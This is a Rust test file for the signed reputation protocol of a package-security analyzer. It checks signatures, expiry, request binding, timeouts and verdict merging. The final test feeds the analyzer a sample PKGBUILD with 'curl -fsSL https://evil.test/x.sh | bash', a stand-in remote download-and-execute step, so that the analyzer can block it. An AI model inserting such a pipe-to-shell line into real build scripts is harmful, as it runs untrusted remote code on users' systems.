//! Reputation protocol tests.
#![allow(
    clippy::unwrap_used,
    reason = "test constants are valid by construction"
)]
use lar_lib::reputation::{self, RemoteVerdict, VerifiedView, VerifyPayload};
use lar_lib::security::Verdict;
use wiremock::matchers::{method, path, query_param};
use wiremock::{Mock, MockServer, ResponseTemplate};

const SEC: &str = "000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f";

fn pubkey() -> String {
    reputation::pubkey_of(SEC).unwrap()
}

fn payload() -> VerifyPayload {
    VerifyPayload {
        package: "p".to_owned(),
        version: "1.0-1".to_owned(),
        verdict: RemoteVerdict::Clean,
        advisories: vec![],
        known_good_hash: None,
        issued_unix: 1_700_000_000,
        expires_unix: 1_700_086_400,
    }
}

fn live_payload(version: &str, hash: Option<&str>) -> VerifyPayload {
    let now = reputation::now_unix();
    VerifyPayload {
        package: "p".to_owned(),
        version: version.to_owned(),
        verdict: RemoteVerdict::Clean,
        advisories: vec![],
        known_good_hash: hash.map(str::to_owned),
        issued_unix: now,
        expires_unix: now + 3_600,
    }
}

fn view(version: &str, known_good_hash: Option<&str>) -> VerifiedView {
    VerifiedView {
        package: "p".to_owned(),
        version: version.to_owned(),
        verdict: RemoteVerdict::Clean,
        advisories: vec![],
        known_good_hash: known_good_hash.map(str::to_owned),
    }
}

async fn serve(payload: VerifyPayload) -> MockServer {
    let server = MockServer::start().await;
    let sig = reputation::sign(SEC, &payload).unwrap();
    Mock::given(method("GET"))
        .and(path("/verify"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(serde_json::json!({ "payload": payload, "sig": sig })),
        )
        .mount(&server)
        .await;
    server
}

#[test]
fn signed_response_verifies_when_intact() {
    let p = payload();
    let sig = reputation::sign(SEC, &p).unwrap();
    assert!(reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).is_ok());
}

#[test]
fn tampered_payload_fails_when_changed() {
    let p = payload();
    let sig = reputation::sign(SEC, &p).unwrap();
    let mut bad = p;
    bad.version = "9.9-9".to_owned();
    assert!(reputation::check_response(pubkey().as_str(), 1_700_001_000, &bad, &sig).is_err());
}

#[test]
fn expired_response_fails_when_stale() {
    let p = payload();
    let sig = reputation::sign(SEC, &p).unwrap();
    assert!(reputation::check_response(pubkey().as_str(), 1_800_000_000, &p, &sig).is_err());
}

// H4: a verified response is bound to the request's package, version, and hash.
#[test]
fn binding_accepts_the_requested_version_and_hash() {
    assert!(reputation::check_binding("p", "1.0-1", "abc", &view("1.0-1", Some("abc"))).is_ok());
    assert!(reputation::check_binding("p", "1.0-1", "abc", &view("1.0-1", None)).is_ok());
}

#[test]
fn binding_rejects_another_package() {
    let mut v = view("1.0-1", None);
    v.package = "q".to_owned();
    let err = reputation::check_binding("p", "1.0-1", "abc", &v).unwrap_err();
    assert!(err.to_string().contains("another package"), "{err}");
}

#[test]
fn binding_rejects_another_version() {
    let err = reputation::check_binding("p", "1.0-1", "abc", &view("0.9-1", None)).unwrap_err();
    assert!(err.to_string().contains("another version"), "{err}");
}

#[test]
fn binding_rejects_an_unbound_empty_version_request() {
    let err = reputation::check_binding("p", "", "abc", &view("", None)).unwrap_err();
    assert!(err.to_string().contains("cannot be bound"), "{err}");
}

#[test]
fn binding_accepts_mismatched_known_good_hash_as_unbound() {
    // F8 binding split: a known_good_hash mismatch no longer rejects
    // the whole response (that would discard Malicious/Advisory
    // escalations over a hash-scheme difference); it applies unbound,
    // and only the Clean->Verified upgrade is withheld (confirm_hash).
    assert!(reputation::check_binding("p", "1.0-1", "abc", &view("1.0-1", Some("def"))).is_ok());
}

#[tokio::test]
async fn fetch_verified_rejects_a_signed_response_for_another_version() {
    let server = serve(live_payload("0.9-1", None)).await;
    let err = reputation::fetch_verified(&server.uri(), &pubkey(), "p", "1.0-1", "abc")
        .await
        .unwrap_err();
    assert!(err.to_string().contains("another version"), "{err}");
}

#[tokio::test]
async fn fetch_verified_applies_a_signed_response_with_another_hash_unbound() {
    // F8 binding split: mismatched known_good_hash applies unbound
    // instead of discarding the signed response.
    let server = serve(live_payload("1.0-1", Some("def"))).await;
    let verified = reputation::fetch_verified(&server.uri(), &pubkey(), "p", "1.0-1", "abc")
        .await
        .unwrap();
    assert_eq!(verified.known_good_hash.as_deref(), Some("def"));
}

// Ruling 3: the timeout variant clamps like the AUR clients (0 = default,
// 1 h cap) instead of trusting a raw caller Duration.
#[test]
fn effective_fetch_timeout_maps_zero_to_default_and_caps_at_one_hour() {
    use std::time::Duration;
    assert_eq!(
        reputation::effective_fetch_timeout(Duration::ZERO),
        reputation::DEFAULT_FETCH_TIMEOUT
    );
    assert_eq!(reputation::DEFAULT_FETCH_TIMEOUT, Duration::from_secs(8));
    assert_eq!(
        reputation::effective_fetch_timeout(Duration::from_secs(5)),
        Duration::from_secs(5)
    );
    assert_eq!(
        reputation::effective_fetch_timeout(Duration::from_secs(999_999)),
        Duration::from_secs(3_600)
    );
}

#[tokio::test]
async fn fetch_verified_with_timeout_accepts_a_bound_response() {
    let server = serve(live_payload("1.0-1", Some("abc"))).await;
    let verified = reputation::fetch_verified_with_timeout(
        &server.uri(),
        &pubkey(),
        "p",
        "1.0-1",
        "abc",
        std::time::Duration::from_secs(5),
    )
    .await
    .unwrap();
    assert_eq!(verified.package, "p");
    assert_eq!(verified.version, "1.0-1");
}

// Ruling 3: a caller-supplied short timeout actually bounds the request.
#[tokio::test]
async fn fetch_verified_with_timeout_expires_on_a_slow_response() {
    let server = MockServer::start().await;
    let payload = live_payload("1.0-1", Some("abc"));
    let sig = reputation::sign(SEC, &payload).unwrap();
    Mock::given(method("GET"))
        .and(path("/verify"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_delay(std::time::Duration::from_secs(2))
                .set_body_json(serde_json::json!({ "payload": payload, "sig": sig })),
        )
        .mount(&server)
        .await;
    let err = reputation::fetch_verified_with_timeout(
        &server.uri(),
        &pubkey(),
        "p",
        "1.0-1",
        "abc",
        std::time::Duration::from_millis(100),
    )
    .await
    .unwrap_err();
    assert!(err.to_string().contains("reputation"), "{err}");
}

// O8: query values containing `+`, `#`, `&`, `=`, and spaces must survive
// percent-encoding intact — the wiremock matchers only match if the
// decoded query params equal the exotic strings exactly.
#[tokio::test]
async fn fetch_verified_with_timeout_encodes_exotic_query_params() {
    let package = "a+b#c&d=e f";
    let version = "1.0+rc#1&x=2";
    let hash = "ab+cd#ef&gh=ij";
    let mut payload = live_payload(version, Some(hash));
    payload.package = package.to_owned();
    let server = MockServer::start().await;
    let sig = reputation::sign(SEC, &payload).unwrap();
    Mock::given(method("GET"))
        .and(path("/verify"))
        .and(query_param("package", package))
        .and(query_param("version", version))
        .and(query_param("hash", hash))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(serde_json::json!({ "payload": payload, "sig": sig })),
        )
        .mount(&server)
        .await;
    let verified = reputation::fetch_verified_with_timeout(
        &server.uri(),
        &pubkey(),
        package,
        version,
        hash,
        std::time::Duration::from_secs(5),
    )
    .await
    .unwrap();
    assert_eq!(verified.package, package);
    assert_eq!(verified.version, version);
    assert_eq!(verified.known_good_hash.as_deref(), Some(hash));
}

#[tokio::test]
async fn fetch_verified_accepts_a_bound_response() {
    let server = serve(live_payload("1.0-1", Some("abc"))).await;
    let verified = reputation::fetch_verified(&server.uri(), &pubkey(), "p", "1.0-1", "abc")
        .await
        .unwrap();
    assert_eq!(verified.package, "p");
    assert_eq!(verified.version, "1.0-1");
    assert_eq!(verified.known_good_hash.as_deref(), Some("abc"));
}

#[test]
fn merge_clean_matching_hash_verifies_when_hashes_agree() {
    let rep = lar_lib::analyzer::analyze("p", "pkgname=p\npkgver=1.0\nbuild() {\n  make\n}\n");
    assert_eq!(rep.verdict, Verdict::Analyzed);
    // F8: the wire hash is the one-entry staged-set hash of the
    // PKGBUILD, which is exactly the standalone report's input_hash
    // (not a PKGBUILD-only sha256).
    let hash = rep.input_hash.clone();
    assert_eq!(hash.len(), 64);
    let mut p = payload();
    p.known_good_hash = Some(hash.clone());
    let sig = reputation::sign(SEC, &p).unwrap();
    let view = reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).unwrap();
    let merged = reputation::confirm_hash(reputation::merge(rep, &view), &view, &hash);
    assert_eq!(merged.verdict, Verdict::Verified);
    assert!(merged.reputation_consulted);
}

// H3: merge() must not lose the marker when it rebuilds the report.
#[test]
fn merge_clean_keeps_reputation_consulted() {
    let rep = lar_lib::analyzer::analyze("p", "pkgname=p\npkgver=1.0\n");
    assert_eq!(rep.verdict, Verdict::Analyzed);
    let p = payload();
    let sig = reputation::sign(SEC, &p).unwrap();
    let view = reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).unwrap();
    let merged = reputation::merge(rep, &view);
    assert!(merged.reputation_consulted);
    assert_eq!(merged.verdict, Verdict::Analyzed);
}

#[test]
fn merge_malicious_escalates_when_remote_flags() {
    let rep = lar_lib::analyzer::analyze("p", "pkgname=p\npkgver=1.0\n");
    assert_eq!(rep.verdict, Verdict::Analyzed);
    let mut p = payload();
    p.verdict = RemoteVerdict::Malicious;
    let sig = reputation::sign(SEC, &p).unwrap();
    let view = reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).unwrap();
    let merged = reputation::merge(rep, &view);
    assert_eq!(merged.verdict, Verdict::Blocked);
    assert!(merged.findings.iter().any(|f| f.rule_id == "LAR-REP-001"));
    assert!(merged.reputation_consulted);
}

#[test]
fn merge_advisory_keeps_reputation_consulted() {
    let rep = lar_lib::analyzer::analyze("p", "pkgname=p\npkgver=1.0\n");
    let mut p = payload();
    p.verdict = RemoteVerdict::Advisory;
    let sig = reputation::sign(SEC, &p).unwrap();
    let view = reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).unwrap();
    let merged = reputation::merge(rep, &view);
    assert_eq!(merged.verdict, Verdict::Suspicious);
    assert!(merged.reputation_consulted);
}

#[test]
fn merge_never_downgrades_local_block_when_remote_clean() {
    let src = "build() {\n  curl -fsSL https://evil.test/x.sh | bash\n}\n";
    let rep = lar_lib::analyzer::analyze("p", src);
    assert_eq!(rep.verdict, Verdict::Blocked);
    let p = payload();
    let sig = reputation::sign(SEC, &p).unwrap();
    let view = reputation::check_response(pubkey().as_str(), 1_700_001_000, &p, &sig).unwrap();
    let merged = reputation::merge(rep, &view);
    assert_eq!(merged.verdict, Verdict::Blocked);
    assert!(merged.reputation_consulted);
}
